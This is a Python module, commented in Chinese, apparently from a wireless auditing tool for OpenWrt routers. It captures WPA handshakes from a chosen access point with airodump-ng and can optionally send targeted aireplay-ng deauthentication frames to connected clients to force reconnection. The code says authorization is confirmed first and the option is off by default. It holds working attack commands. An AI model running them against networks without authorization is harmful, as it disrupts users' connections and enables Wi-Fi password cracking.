"""OpenWrt 定向四次握手任务接口。"""

import re
import time
from dataclasses import dataclass
from pathlib import PurePosixPath

from modules.capture_services.openwrt.command_builder import (
    normalize_bssid,
    normalize_channel,
    quote_argument,
)
from modules.capture_services.openwrt.result_converter import scan_eapol_presence
from modules.capture_services.openwrt.wireless_diagnostics import (
    collect_tool_failure_diagnostics,
)

# 单轮去认证帧数与轮间隔：小剂量、多间隔；客户端上限防止打成风暴。
_DEAUTH_COUNT = 5
_DEAUTH_INTERVAL = 20
_DEAUTH_MAX_CLIENTS = 8


@dataclass(frozen=True)
class HandshakeCaptureResult:
    """H 任务保留的原始 CAP 产物；文件存在不代表已经包含有效握手。

    has_eapol 是本地 EAPOL 存在性初筛结论：True 发现 EAPOL、False 确认没有、
    None 无法判断；是否为完整握手仍由后续转换器确认。
    """

    cap_path: str
    bssid: str
    ssid: str
    has_eapol: bool | None = None


@dataclass(frozen=True)
class HandshakeCaptureUpdate:
    """H worker 发给主线程的有限时长进度，不直接修改页面。"""

    elapsed: int
    total: int


class OpenWrtHandshakeCapture:
    """按目标抓取握手；主动断连必须由页面提前确认后作为普通参数传入。"""

    def __init__(self, command_runner, process_manager):
        self.command_runner = command_runner
        self.process_manager = process_manager

    def capture_passive(
        self,
        workspace,
        monitor_interface,
        session_id,
        target,
        seconds,
        workspace_manager,
        cancel_event=None,
        progress_callback=None,
        active_deauth=False,
    ):
        """采集单个目标的原始 CAP，默认被动等待。

        参数：target 是已扫描的 AccessPointInfo；seconds 是有限总时长；
        active_deauth 为真时，每隔固定间隔对目标已发现客户端逐个发送少量去认证帧
        （迫使重连以产生握手），必须由页面层提前确认授权（设置开关默认关闭，
        启动确认按开关如实分支）。返回
        HandshakeCaptureResult。副作用：启动并停止本任务 A 工具进程、同步原始 CAP；
        去认证使用逐条短命令（结束即退出，无常驻进程可清理），取消时不再发起新一轮；
        不修改 UCI，调用方负责 M 接口和工作目录的最终清理。
        """

        bssid = normalize_bssid(target.bssid)
        channel = normalize_channel(target.channel)
        duration = max(5, min(int(seconds), 3600))
        client_macs = self._ordered_client_macs(target)
        prefix = PurePosixPath(workspace.remote_dir) / "handshake"
        remote_cap = PurePosixPath(f"{prefix}-01.cap")
        command = (
            "airodump-ng "
            f"--bssid {quote_argument(bssid)} --channel {channel} "
            "--write-interval 1 --output-format pcap "
            f"--write {quote_argument(str(prefix))} {quote_argument(monitor_interface)}"
        )
        handle = self.process_manager.start(
            "airodump-ng",
            command,
            session_id,
            str(workspace.remote_dir),
            cancel_event,
        )
        body_failed = True
        try:
            self._verify_tuned_channel(handle, monitor_interface, channel, cancel_event)
            started = time.monotonic()
            deadline = started + duration
            last_second = -1
            next_deauth = started + _DEAUTH_INTERVAL if active_deauth and client_macs else None
            while time.monotonic() < deadline:
                if cancel_event is not None and cancel_event.is_set():
                    raise RuntimeError("定向握手抓包已取消。")
                if not self.process_manager.is_running(handle, cancel_event):
                    detail = self.process_manager.early_exit_detail(handle, cancel_event)
                    diag_name = collect_tool_failure_diagnostics(
                        self.command_runner,
                        workspace,
                        workspace_manager,
                        "airodump",
                        cancel_event,
                    )
                    raise RuntimeError(
                        "定向抓包进程在完成前意外退出，请检查目标信道、无线驱动和工具版本。"
                        + (f"远端日志末尾：{detail}" if detail else "")
                        + ("；无线诊断已一并保留。" if diag_name else "")
                    )
                now = time.monotonic()
                if next_deauth is not None and now >= next_deauth:
                    self._deauth_clients(
                        bssid, client_macs, monitor_interface, cancel_event
                    )
                    next_deauth = now + _DEAUTH_INTERVAL
                elapsed = min(duration, int(time.monotonic() - started))
                if progress_callback is not None and elapsed != last_second:
                    progress_callback(HandshakeCaptureUpdate(elapsed, duration))
                    last_second = elapsed
                time.sleep(min(0.5, max(0.0, deadline - time.monotonic())))
            body_failed = False
        finally:
            try:
                self.process_manager.stop(handle)
            except Exception:
                # 停止命令失败时句柄已由管理器保留；任务主体已失败时优先报告原错误。
                if not body_failed:
                    raise
        if cancel_event is not None and cancel_event.is_set():
            raise RuntimeError("定向握手抓包已取消。")
        exists = self.command_runner.run(
            "verify_handshake_cap",
            f"test -s {quote_argument(str(remote_cap))}",
            timeout=8,
            cancel_event=cancel_event,
        )
        if exists.exit_code != 0:
            raise RuntimeError(
                "定向抓包没有生成原始 CAP，请确认目标仍在当前信道并检查无线驱动。"
            )
        local_cap = workspace.local_dir / "handshake.cap"
        workspace_manager.download_atomic(remote_cap, local_cap)
        if progress_callback is not None:
            progress_callback(HandshakeCaptureUpdate(duration, duration))
        return HandshakeCaptureResult(
            str(local_cap),
            bssid,
            str(target.ssid or ""),
            scan_eapol_presence(local_cap),
        )

    def _verify_tuned_channel(self, handle, monitor_interface, channel, cancel_event):
        """确认抓包网卡已切到目标信道，最多等待约 15 秒。

        参数：handle 是本任务 A 工具句柄；channel 是目标信道。读不到信道时放行（避免
        在输出格式特殊的驱动上误杀）；明确读到不一致的信道时抛错，调用方 finally 会
        停止抓包进程。副作用：执行只读的 `iw dev info`。
        """

        deadline = time.monotonic() + 15
        readable = False
        last_seen = 0
        while time.monotonic() < deadline:
            if cancel_event is not None and cancel_event.is_set():
                raise RuntimeError("定向握手抓包已取消。")
            if not self.process_manager.is_running(handle, cancel_event):
                return
            result = self.command_runner.run(
                "read_monitor_channel",
                f"iw dev {quote_argument(monitor_interface)} info 2>/dev/null",
                timeout=8,
                cancel_event=cancel_event,
            )
            if result.exit_code == 0:
                match = re.search(r"channel\s+(\d+)\s*\(", result.stdout or "")
                if match:
                    readable = True
                    last_seen = int(match.group(1))
                    if last_seen == channel:
                        return
            time.sleep(1)
        if readable:
            raise RuntimeError(
                f"网卡未能切到目标信道 {channel}（当前在信道 {last_seen}）。"
                "如该频段被路由器自身无线占用，请确认接管后重试，或改用与本机同信道目标。"
            )

    @staticmethod
    def _ordered_client_macs(target):
        """返回按信号强度排序的客户端 MAC 列表，最多取前若干个。

        参数：target 是已扫描的 AccessPointInfo。格式非法的 MAC 直接丢弃；
        信号未知按最弱处理。调用方用它决定每轮定点去认证的对象。
        """

        scored = []
        for client in getattr(target, "clients", ()) or ():
            try:
                mac = normalize_bssid(getattr(client, "mac", ""))
            except ValueError:
                continue
            power = getattr(client, "power", None)
            scored.append((-(power if isinstance(power, int) else -999), mac))
        scored.sort()
        seen = []
        for _score, mac in scored:
            if mac not in seen:
                seen.append(mac)
            if len(seen) >= _DEAUTH_MAX_CLIENTS:
                break
        return seen

    def _deauth_clients(self, bssid, client_macs, monitor_interface, cancel_event):
        """对给定客户端逐个发送定点去认证小包，返回成功轮数。

        每条都是打完即退的短命令，没有常驻进程可管理；轮与轮之间检查取消，
        取消后不再发起新一轮。永远逐个定点（-c），绝不发广播去认证。
        参数非法或命令失败只跳过该客户端，不中断任务，最终以 EAPOL 初筛定论。
        """

        if cancel_event is not None and cancel_event.is_set():
            raise RuntimeError("定向握手抓包已取消。")
        interface = str(monitor_interface or "").strip()
        if not interface:
            return 0
        sent = 0
        for mac in client_macs:
            if cancel_event is not None and cancel_event.is_set():
                raise RuntimeError("定向握手抓包已取消。")
            command = (
                "aireplay-ng "
                f"-0 {_DEAUTH_COUNT} -a {quote_argument(bssid)} "
                f"-c {quote_argument(mac)} {quote_argument(interface)} "
                "--ignore-negative-one"
            )
            try:
                result = self.command_runner.run(
                    "deauth_client", command, timeout=15, cancel_event=cancel_event
                )
            except Exception:
                continue
            if result.cancelled:
                raise RuntimeError("定向握手抓包已取消。")
            if result.exit_code == 0:
                sent += 1
            # 与 Mint 原版一致：客户端之间间隔 1 秒，避免连续注入。
            time.sleep(1)
        return sent
